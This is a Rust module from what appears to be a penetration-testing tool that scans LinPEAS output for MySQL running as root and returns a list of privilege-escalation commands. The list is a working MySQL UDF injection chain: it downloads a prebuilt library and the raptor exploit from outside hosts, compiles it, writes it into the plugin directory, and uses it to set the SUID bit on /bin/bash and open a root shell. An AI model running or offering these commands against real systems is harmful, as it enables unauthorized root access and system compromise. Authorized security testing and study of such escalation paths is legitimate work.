//! Detect MySQL running as root for UDF injection from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;

fn proc_root_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)^\s*root\s+\S+\s+.*\bmysqld?\b").unwrap())
}

fn user_root_flag_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)\bmysqld\b.*--user=root").unwrap())
}

fn creds_user_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^\s*[Uu]ser\s*:\s*root\s*$").unwrap())
}

fn creds_user_tab_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^\s*[Uu]ser\s+root\s*$").unwrap())
}

/// Return True if MySQL is detected running as root in the section text.
pub fn parse_mysql_section(section_text: &str) -> bool {
    for line in section_text.lines() {
        if proc_root_re().is_match(line)
            || user_root_flag_re().is_match(line)
            || creds_user_re().is_match(line)
            || creds_user_tab_re().is_match(line)
        {
            return true;
        }
    }
    false
}

pub fn generate_commands() -> Vec<String> {
    vec![
        "mysql -u root -e \"select @@version\"".to_string(),
        "wget https://raw.githubusercontent.com/sqlmapproject/sqlmap/master/data/udf/mysql/linux/64/lib_mysqludf_sys.so_ -O /tmp/udf.so".to_string(),
        "mysql -u root -e \"use mysql; create table exploit(line blob); insert into exploit values(load_file('/tmp/udf.so')); select * from exploit into dumpfile '/usr/lib/mysql/plugin/udf.so'; create function sys_exec returns integer soname 'udf.so'; select sys_exec('chmod +s /bin/bash');\"".to_string(),
        "/bin/bash -p".to_string(),
        "# Alternative (raptor UDF exploit):".to_string(),
        "wget https://www.exploit-db.com/download/1518 -O /tmp/raptor_udf.c".to_string(),
        "gcc -g -c /tmp/raptor_udf.c -fPIC -o /tmp/raptor_udf.o".to_string(),
        "gcc -g -shared -Wl,-soname,raptor.so -o /tmp/raptor.so /tmp/raptor_udf.o -lc".to_string(),
        "mysql -u root -e \"use mysql; create table foo(line blob); insert into foo values(load_file('/tmp/raptor.so')); select * from foo into dumpfile '/usr/lib/mysql/plugin/raptor.so'; create function do_system returns integer soname 'raptor.so'; select do_system('chmod +s /bin/bash');\"".to_string(),
        "/bin/bash -p".to_string(),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    if !parse_mysql_section(section_text) {
        return Vec::new();
    }
    vec![Finding {
        severity: "HIGH".to_string(),
        ftype: "mysql_udf".to_string(),
        commands: generate_commands(),
        ..Default::default()
    }]
}
